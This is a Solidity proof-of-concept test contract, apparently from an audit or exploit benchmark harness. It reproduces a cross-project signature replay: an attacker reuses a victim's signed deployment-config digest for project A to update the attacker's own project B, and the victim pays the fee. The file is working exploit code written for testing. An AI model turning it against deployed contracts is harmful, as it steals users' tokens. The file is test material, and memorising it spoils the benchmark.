// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_268_L03_r1 is ExhibitHarness {
    uint256 private constant PK = 0xA11CE;
    address private constant BOB = address(0xB0B);
    address private constant WORKER = address(0x1234);

    string private constant PROPOSAL = "proposal";
    string private constant SERVER = "https://server";
    string private constant CONFIG = "config";
    string private constant SIGN_SERVER = "app.crestal.network";

    function exploit() internal override {
        address alice = vm.addr(PK);

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100);

        mockToken.mint(alice, 1000);
        vm.prank(alice);
        mockToken.approve(address(blueprint), 1000);

        _victim(alice);
        _attacker(BOB);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        bytes32 projectA = bytes32(uint256(1));
        bytes32 projectB = bytes32(uint256(2));

        _createAndPickup(alice, projectA);
        bytes32 reqB = _createAndPickup(BOB, projectB);

        bytes memory sig = _sign(projectA);
        uint256 beforeBal = mockToken.balanceOf(alice);

        vm.prank(BOB);
        (bool ok,) = address(blueprint).call(
            abi.encodeWithSignature(
                "updateWorkerDeploymentConfigWithSig(address,bytes32,bytes32,string,bytes)",
                address(mockToken),
                projectB,
                reqB,
                CONFIG,
                sig
            )
        );

        assertTrue(ok, "cross-project replay failed");
        assertEq(mockToken.balanceOf(alice), beforeBal - 100, "fee not charged");
    }

    function _createAndPickup(address user, bytes32 pid) private returns (bytes32 req) {
        vm.prank(user);
        req = blueprint.createAgentWithToken(pid, PROPOSAL, address(0), SERVER, address(mockToken));
        vm.prank(WORKER);
        blueprint.submitDeploymentRequest(pid, req);
    }

    function _sign(bytes32 pid) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, CONFIG, SIGN_SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        return abi.encodePacked(r, s, v);
    }
}
